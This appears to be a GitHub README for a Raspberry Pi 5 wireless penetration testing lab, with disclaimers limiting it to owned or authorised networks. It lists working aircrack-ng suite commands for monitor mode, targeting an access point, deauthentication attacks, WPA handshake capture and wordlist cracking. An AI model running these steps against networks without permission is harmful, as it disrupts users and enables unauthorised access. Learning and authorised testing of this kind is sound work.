# Raspberry-Pi-Portable-Wi-Fi-Hacking-Lab-Ethical-Use-Only-
This project turns a Raspberry Pi 5 into a fully functional wireless penetration testing lab, capable of capturing WPA handshakes and performing real-time wireless reconnaissance.

    ⚠️ This was done strictly for educational purposes and lab-controlled environments. Unauthorized network access is illegal.

✅ What This Project Can Do

    🔍 Discover live wireless access points and client devices

    📡 Enter monitor mode and capture 802.11 traffic

    🛰️ Launch deauthentication attacks to force handshake retransmission

    🔐 Capture and verify WPA 4-way handshakes

    🧠 (Optional) Crack handshakes using wordlists like rockyou.txt

🧰 Tools & Technologies

    Raspberry Pi 5 (Kali Linux ARM image)

    ZSecurity Atheros AR9271 (2.4GHz, monitor/injection capable)

    airmon-ng, airodump-ng, aireplay-ng, aircrack-ng

    Optional: nmcli for static IP configuration

📂 Folder Structure

/
├── handshake-01.cap            # Example: handshake capture
├──TargetName-01.cap             # Successful handshake capture
├── scripts/
│   └── wlan_monitor.sh         # Custom script to enable monitor mode
├── wordlists/
│   └── rockyou.txt             # (optional) Common passwords

🧪 Ethical Workflow

    Enable monitor mode:

sudo ip link set wlan1 down
sudo iw dev wlan1 set type monitor
sudo ip link set wlan1 up

Scan for live networks:

sudo airodump-ng wlan1

Target an AP and capture handshake:

sudo airodump-ng -c <channel> --bssid <AP_MAC> -w capture wlan1

Send deauth packets to force reconnection:

sudo aireplay-ng --deauth 10 -a <AP_MAC> wlan1

Verify handshake:

aircrack-ng capture-01.cap

(Optional) Attempt cracking with a wordlist:

    aircrack-ng -w rockyou.txt -b <AP_MAC> capture-01.cap

🧠 What This Teaches

    Wireless network vulnerabilities (especially WPA/WPA2)

    Ethical hacking workflows

    How attackers operate — so defenders can prevent them

    Importance of changing default ISP passwords

🚫 Disclaimer

This project is for educational and lawful purposes only.
Do not use this on any network you don’t own or have explicit permission to test.
